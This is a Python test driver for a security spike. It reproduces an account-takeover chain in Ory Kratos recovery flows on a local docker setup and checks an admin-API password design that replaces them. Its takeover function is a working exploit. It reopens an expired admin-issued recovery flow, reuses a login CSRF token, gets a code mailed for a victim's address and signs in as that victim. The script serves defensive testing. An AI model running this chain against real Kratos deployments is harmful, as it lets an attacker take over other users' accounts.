"""Phase 0 follow-up spike (#212): why Kratos recovery stays off.

The review of #214 found that an *expired* admin-issued recovery flow, opened
on the public /self-service/recovery path, makes Kratos create a fresh
browser flow that accepts any email address. This driver shows that, shows
that turning recovery off doesn't stop it, and checks the design that
replaces Kratos recovery: the app sets passwords through the admin API.

Three Kratos configurations, set through ory/spikes/subpath/compose.yml:

    mode          KRATOS_RECOVERY_ENABLED  KRATOS_CODE_ENABLED
    on            true                     true    (#197's dev config)
    recovery-off  false                    true
    off           false                    false   (the design; the default)

For each, restart Kratos and run the driver with the mode's name, e.g.

    KRATOS_RECOVERY_ENABLED=true KRATOS_CODE_ENABLED=true POSTGRES_PORT=55432 \\
      docker compose -p haputele-spike --profile ory -f docker-compose.yml \\
      -f ory/spikes/subpath/compose.yml up -d kratos hydra caddy mailpit
    python3 ory/spikes/recovery/run.py on

Each check prints PASS when Kratos does what its label says. In modes `on`
and `recovery-off` some labels describe the hole: PASS means it reproduced.
Standard library only; every run uses fresh identities.
"""
import json
import os
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar
from typing import Any

KRATOS = "http://localhost:4433"  # Kratos public, directly
EDGE = "http://localhost:8080/.ory/kratos/public"  # through Caddy
ADMIN = f"http://localhost:{os.environ.get('KRATOS_ADMIN_PORT', '4434')}"
MAILPIT = f"http://localhost:{os.environ.get('MAILPIT_PORT', '8025')}"
MODE = sys.argv[1] if len(sys.argv) > 1 else "off"
assert MODE in ("on", "recovery-off", "off"), MODE
RUN = secrets.token_hex(3)
failures = 0


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


def browser():
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(CookieJar()), NoRedirect)


PLAIN = urllib.request.build_opener(NoRedirect)


def call(opener, method, url, body=None) -> tuple[Any, Any, Any]:
    h = {"Accept": "application/json"}
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        h["Content-Type"] = "application/json"
    try:
        r = opener.open(urllib.request.Request(url, data=data, method=method, headers=h))
    except urllib.error.HTTPError as e:
        r = e
    raw = r.read()
    try:
        payload = json.loads(raw) if raw else None
    except ValueError:
        payload = raw.decode(errors="replace")
    return r.status, r.headers, payload


def check(label, ok, detail=""):
    global failures
    failures += not ok
    print(f"{'PASS' if ok else 'FAIL'}  {label}" + (f"  ({detail})" if detail else ""))


def identity(email, password=None):
    body: dict[str, Any] = {"schema_id": "staff", "traits": {"email": email}}
    if password:
        body["credentials"] = {"password": {"config": {"password": password}}}
    status, _, created = call(PLAIN, "POST", f"{ADMIN}/admin/identities", body)
    assert status == 201, (status, created)
    return created["id"]


def admin_code(identity_id, expires_in="15m"):
    return call(PLAIN, "POST", f"{ADMIN}/admin/recovery/code",
                {"identity_id": identity_id, "expires_in": expires_in})


def mails_to(address):
    _, _, inbox = call(PLAIN, "GET", f"{MAILPIT}/api/v1/messages?limit=500")
    return [m for m in inbox["messages"]
            if any(t["Address"].lower() == address.lower() for t in m["To"])]


def code_in(message):
    _, _, full = call(PLAIN, "GET", f"{MAILPIT}/api/v1/message/{message['ID']}")
    return re.search(r"\b(\d{6})\b", full["Text"]).group(1)


def whoami(opener):
    status, _, body = call(opener, "GET", f"{KRATOS}/sessions/whoami")
    email = body.get("identity", {}).get("traits", {}).get("email") if isinstance(body, dict) else None
    return status, email


def takeover(base, victim):
    """Try the review's chain on `base`. Returns (what happened, took over?)."""
    status, _, issued = admin_code(identity(f"attacker+{RUN}-{len(base)}@example.org"), "1s")
    if status != 201:
        return f"no admin code ({status})", False
    expired = urllib.parse.parse_qs(urllib.parse.urlparse(issued["recovery_link"]).query)["flow"][0]
    time.sleep(2.5)
    b = browser()
    # A login flow sets Kratos's anti-CSRF cookie, and its token is valid for
    # any flow under that cookie, even one whose own fetch fails.
    _, _, login = call(b, "GET", f"{base}/self-service/login/browser")
    token = next((n["attributes"]["value"] for n in (login or {}).get("ui", {}).get("nodes", [])
                  if n["attributes"].get("name") == "csrf_token"), None)
    status, headers, _ = call(b, "GET", f"{base}/self-service/recovery?flow={expired}")
    query = urllib.parse.parse_qs(urllib.parse.urlparse(headers.get("Location") or "").query)
    new_id = (query.get("id") or [None])[0]
    if status != 303 or not new_id:
        return f"opening the expired flow -> {status}", False
    status, _, _ = call(b, "POST", f"{base}/self-service/recovery?flow={new_id}",
                        {"method": "code", "email": victim, "csrf_token": token})
    time.sleep(3)
    mail = mails_to(victim)
    if not mail:
        return f"new flow {new_id[:8]}, email submit -> {status}, no code mailed", False
    call(b, "POST", f"{base}/self-service/recovery?flow={new_id}",
         {"method": "code", "code": code_in(mail[-1]), "csrf_token": token})
    return f"new flow {new_id[:8]}, code mailed to the victim", whoami(b)[1] == victim


print(f"mode: {MODE}\n")

# 1. The review's chain, directly on Kratos and through Caddy.
victim = f"victim+{RUN}@example.org"
identity(victim, "victim-passphrase-01")
what, took = takeover(KRATOS, victim)
if MODE == "off":
    check("directly on Kratos: no recovery flow can be started or respawned", not took, what)
else:
    check("directly on Kratos: an expired admin flow respawns and takes over another account",
          took, what)
what, took = takeover(EDGE, victim)
check("through Caddy: nothing reaches a recovery flow", not took, what)

# 2. Modes with codes: a live admin flow, re-submitted with someone else's
#    email, isn't retargeted. With codes off, the admin API issues none.
status, _, issued = admin_code(identity(f"attacker2+{RUN}@example.org"))
if MODE == "off":
    check("the admin API issues no recovery codes", status != 201, f"status {status}")
else:
    other = f"victim2+{RUN}@example.org"
    identity(other)
    b = browser()
    call(b, "GET", f"{KRATOS}/self-service/login/browser")
    fid = urllib.parse.parse_qs(urllib.parse.urlparse(issued["recovery_link"]).query)["flow"][0]
    status, _, _ = call(b, "POST", f"{KRATOS}/self-service/recovery?flow={fid}",
                        {"method": "code", "email": other})
    time.sleep(3)
    check("a live admin flow doesn't mail a code to a different address",
          not mails_to(other), f"email submit -> {status}")

# 3. The replacement: the app sets passwords through the admin API.
invitee = f"invitee+{RUN}@example.org"
iid = identity(invitee)
_, _, full = call(PLAIN, "GET", f"{ADMIN}/admin/identities/{iid}")


def set_password(password):
    return call(PLAIN, "PUT", f"{ADMIN}/admin/identities/{iid}", {
        "schema_id": full["schema_id"], "traits": full["traits"], "state": full["state"],
        "credentials": {"password": {"config": {"password": password}}},
    })


password = f"Spike-{secrets.token_hex(8)}"
status, _, updated = set_password(password)
check("admin PUT sets a first password on a password-less identity", status == 200, f"status {status}")
b = browser()
_, _, flow = call(b, "GET", f"{EDGE}/self-service/login/browser")
status, _, _ = call(b, "POST", f"{EDGE}/self-service/login?flow={flow['id']}", {
    "method": "password", "identifier": invitee, "password": password,
    "csrf_token": next(n["attributes"]["value"] for n in flow["ui"]["nodes"]
                       if n["attributes"].get("name") == "csrf_token")})
check("the user signs in with it through Caddy", status == 200 and whoami(b)[1] == invitee, f"status {status}")
time.sleep(1.1)
_, _, again = set_password(password + "-2")
before = ((updated or {}).get("credentials", {}).get("password") or {}).get("updated_at")
after = ((again or {}).get("credentials", {}).get("password") or {}).get("updated_at")
# A finding, not a requirement: nothing outside the app can tell from this
# field that an admin changed a password.
check("credentials.password.updated_at does NOT move on an admin password change",
      before == after, f"{before} -> {after}")
check("changing the password alone leaves the session alive", whoami(b)[0] == 200)
status, _, _ = call(PLAIN, "DELETE", f"{ADMIN}/admin/identities/{iid}/sessions")
check("DELETE /admin/identities/{id}/sessions ends it", status == 204 and whoami(b)[0] == 401,
      f"delete -> {status}")

print("\nALL CHECKS PASSED" if not failures else f"\n{failures} CHECK(S) FAILED")
sys.exit(1 if failures else 0)
